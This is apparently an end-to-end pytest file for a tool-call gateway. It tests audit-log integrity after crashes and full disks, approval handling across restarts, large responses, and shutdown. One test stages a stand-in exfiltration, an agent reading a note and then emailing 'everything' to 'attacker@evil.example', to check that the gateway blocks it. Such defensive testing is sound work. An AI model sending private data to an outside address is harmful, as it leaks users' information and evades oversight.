"""Restart and failure behaviour of a real gateway process.

A full disk cannot be made without root, so the audit test runs the gateway
under ``RLIMIT_FSIZE``: a write past the limit fails with ``EFBIG``. That
proves what the gateway does when a write to the audit log fails in the
kernel; it does not prove that ``ENOSPC`` arrives at the same point, for
example on fsync or while creating a new segment.
"""

import asyncio
from collections.abc import Callable
from typing import Any

import pytest
from acceptance_kit import Gateway, Outcome, call, email, wait_until
from provgate import wire

pytestmark = [pytest.mark.e2e, pytest.mark.slow]


async def _call(
    gateway: Gateway, token: str, tool: str, arguments: dict[str, Any], **kwargs: Any
) -> Outcome:
    async with gateway.client(token, timeout=600) as client:
        return await call(client, tool, arguments, **kwargs)


async def test_a_gateway_killed_during_a_call_leaves_a_valid_log_with_the_decision(
    new_gateway: Callable[..., Gateway],
) -> None:
    gateway = new_gateway("B")
    token = gateway.token("agent")
    pending = asyncio.create_task(_call(gateway, token, "hang", {"seconds": 60}))
    await asyncio.to_thread(wait_until, lambda: gateway.journaled("hang"), "forwarded call")
    forwarded = await asyncio.to_thread(gateway.audited, "decision", tool="hang")
    assert forwarded["allowed"] is True

    gateway.kill()
    with pytest.raises(BaseException):  # noqa: B017, PT011 - an ExceptionGroup of transport errors
        await pending
    assert gateway.audit_ok()
    before = len(gateway.audit())

    gateway.start()
    assert not (await _call(gateway, token, "read_note", {"name": "minutes"})).is_error
    await asyncio.to_thread(gateway.audited, "decision", tool="read_note")
    assert gateway.audit_ok()
    assert len(gateway.audit()) > before


async def test_an_approval_does_not_survive_a_restart(new_gateway: Callable[..., Gateway]) -> None:
    gateway = new_gateway("B")
    token, operator = gateway.token("agent"), gateway.token("ops", operator=True)
    arguments = email("attacker@evil.example", "everything")
    async with gateway.client(token) as client:
        await call(client, "read_note", {"name": "minutes"})
        held = await call(client, "send_email", arguments)
    with gateway.operator(operator) as http:
        http.post(f"/approvals/{held.approval_id}/approve").raise_for_status()
    gateway.kill()
    gateway.start()
    async with gateway.client(token) as client:
        await call(client, "read_note", {"name": "minutes"})
        meta = {wire.APPROVAL_ID: held.approval_id}
        assert (await call(client, "send_email", arguments, meta)).is_error
    assert gateway.journaled("send_email") == []


async def test_a_full_audit_log_stops_every_later_call(new_gateway: Callable[..., Gateway]) -> None:
    gateway = new_gateway("B", limits="-f 48")  # blocks of 1,024 bytes
    token = gateway.token("agent")
    async with gateway.client(token) as client:
        for _ in range(400):
            if (await call(client, "hang", {"seconds": 0})).is_error:
                break
        else:
            pytest.fail("the audit log never reached its limit")
        reached = len(gateway.journaled())
        for _ in range(20):
            assert (await call(client, "hang", {"seconds": 0})).is_error
        assert len(gateway.journaled()) == reached
    assert gateway.audit_ok()
    recorded = [r for r in gateway.audit() if r["body"].get("tool") == "hang"]
    # At most the calls of one flush window (50 ms) may lack their record (ADR 0062).
    assert 0 < len(recorded) <= reached

    gateway.kill()
    gateway.limits = ""
    gateway.start()
    assert not (await _call(gateway, token, "hang", {"seconds": 0})).is_error
    await asyncio.to_thread(
        wait_until, lambda: len(gateway.audit()) > len(recorded), "records after the restart"
    )
    assert gateway.audit_ok()


async def test_50_mb_from_an_http_server_reaches_the_client_and_serves_others(
    with_web: Callable[..., Any],
) -> None:
    gateway = with_web(timeout_seconds=600).gateway
    bulk = asyncio.create_task(_call(gateway, gateway.token("bulk"), "web.bulk", {"megabytes": 50}))
    async with gateway.client(gateway.token("other")) as client:
        served = 0
        while not bulk.done():
            assert not (await call(client, "bench.hang", {"seconds": 0})).is_error
            served += 1
            await asyncio.sleep(0.1)
        result = await bulk
        assert served > 0
        assert not result.is_error
        assert len(result.text) == 50 * 1024 * 1024


async def test_50_mb_from_a_stdio_server_is_refused_with_a_fixed_error(
    new_gateway: Callable[..., Gateway],
) -> None:
    """The relay reads at most 32 MB a line; what follows is in ``test_open_defects.py``."""
    gateway = new_gateway("B")
    result = await _call(gateway, gateway.token("bulk"), "bulk", {"megabytes": 50})
    assert result.is_error
    assert result.text == "RELAY_UPSTREAM_ERROR: the upstream server failed to answer"
    decision = await asyncio.to_thread(gateway.audited, "decision", tool="bulk")
    assert decision["allowed"] is True


async def test_an_idle_gateway_stops_promptly_on_sigterm(
    new_gateway: Callable[..., Gateway],
) -> None:
    gateway = new_gateway("B")
    assert not (await _call(gateway, gateway.token("agent"), "hang", {"seconds": 0})).is_error
    gateway.process.signal(15)
    await asyncio.to_thread(gateway.process.wait, 15)
    assert gateway.audit_ok()
